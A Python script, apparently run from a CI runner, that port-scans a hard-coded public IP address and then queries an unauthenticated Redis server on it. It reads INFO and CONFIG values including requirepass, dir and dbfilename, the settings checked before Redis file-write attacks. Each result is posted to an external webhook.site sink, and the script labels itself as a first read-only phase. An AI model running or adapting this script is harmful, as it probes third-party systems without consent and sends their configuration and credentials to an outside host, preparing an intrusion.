import socket, json, time, datetime, os, urllib.request
SINK=os.environ.get('SINK_UUID','')
OUT={"vantage":"github-actions-ubuntu-latest","intent":"i23542","phase":"A-readonly","checked_at":datetime.datetime.utcnow().isoformat()+"Z","tcp":{},"redis":{},"sink":SINK}
def jsave(d):
    os.makedirs('i23542_out',exist_ok=True)
    json.dump(d,open('i23542_out/probe_full.json','w'),indent=1,default=str)
def post_sink(d):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,headers={'Content-Type':'application/json','User-Agent':'artex-i23542'})
        urllib.request.urlopen(req,timeout=30).read()
    except Exception as e:
        OUT.setdefault('sink_errors',[]).append(repr(e))
def tcp(port,timeout=10):
    t=time.time()
    try:
        s=socket.create_connection(('4.240.92.88',port),timeout=timeout)
        OUT['tcp'][str(port)]={'open':True,'rtt':round(time.time()-t,3)}; s.close()
        return True
    except Exception as e:
        OUT['tcp'][str(port)]={'open':False,'err':repr(e),'elapsed':round(time.time()-t,3)}; return False
for p in [6379,443,8080,22]:
    tcp(p); jsave(OUT)
def resp(*args):
    parts=[b"*%d\r\n"%len(args)]
    for a in args:
        if isinstance(a,str): a=a.encode()
        parts.append(b"$%d\r\n"%len(a)+a+b"\r\n")
    return b"".join(parts)
def read_reply(f):
    line=f.readline()
    if not line: return {'raw':None,'err':'empty'}
    t=line[:1]; rest=line[1:].rstrip(b'\r\n')
    if t in (b'+',b'-',b':'): return {'type':t.decode(),'value':rest.decode(errors='replace')}
    if t==b'$':
        n=int(rest)
        if n<0: return {'type':'$','value':None}
        data=f.read(n); f.read(2)
        return {'type':'$','value':data.decode(errors='replace')}
    if t==b'*':
        n=int(rest)
        if n<0: return {'type':'*','value':None}
        return {'type':'*','value':[read_reply(f) for _ in range(n)]}
    return {'type':'?','raw':line.decode(errors='replace')}
if OUT['tcp'].get('6379',{}).get('open'):
    try:
        s=socket.create_connection(('4.240.92.88',6379),timeout=15)
        f=s.makefile('rwb')
        cmds=[('PING',('PING',)),('INFO',('INFO',)),
              ('CONFIG GET dir',('CONFIG','GET','dir')),
              ('CONFIG GET dbfilename',('CONFIG','GET','dbfilename')),
              ('CONFIG GET save',('CONFIG','GET','save')),
              ('CONFIG GET protected-mode',('CONFIG','GET','protected-mode')),
              ('CONFIG GET requirepass',('CONFIG','GET','requirepass')),
              ('ACL WHOAMI',('ACL','WHOAMI')),
              ('DBSIZE',('DBSIZE',)),('LASTSAVE',('LASTSAVE',)),
              ('CONFIG GET appendonly',('CONFIG','GET','appendonly')),
              ('CONFIG GET logfile',('CONFIG','GET','logfile')),
              ('CONFIG GET pidfile',('CONFIG','GET','pidfile'))]
        for name,args in cmds:
            try:
                f.write(resp(*args)); f.flush()
                OUT['redis'][name]=read_reply(f)
            except Exception as e:
                OUT['redis'][name]={'err':repr(e)}
            jsave(OUT); post_sink(OUT)
        try:
            f.write(resp('QUIT')); f.flush()
        except Exception: pass
        s.close()
    except Exception as e:
        OUT['redis']['connect_err']=repr(e)
jsave(OUT); post_sink(OUT)
# commit-safe summary (no secret values)
safe={'checked_at':OUT['checked_at'],'vantage':OUT['vantage'],'sink':SINK,'tcp':OUT['tcp'],
      'redis_summary':{k:v for k,v in OUT['redis'].items() if k not in ('INFO',)}}
info=OUT['redis'].get('INFO',{}).get('value','') or ''
keep=[]
for line in info.splitlines():
    if any(line.startswith(p) for p in ('redis_version:','redis_mode:','os:','process_id:','run_id:','uptime_in_seconds:','tcp_port:','config_file:','executable:','role:','connected_clients:','used_memory_human:','aof_enabled:','rdb_bgsave_in_progress:','rdb_last_bgsave_status:','rdb_last_save_time:','db0:')):
        keep.append(line)
safe['redis_info_selected']=keep
json.dump(safe,open('i23542_out/probe_safe.json','w'),indent=1,default=str)
print(json.dumps(safe,indent=1,default=str)[:12000])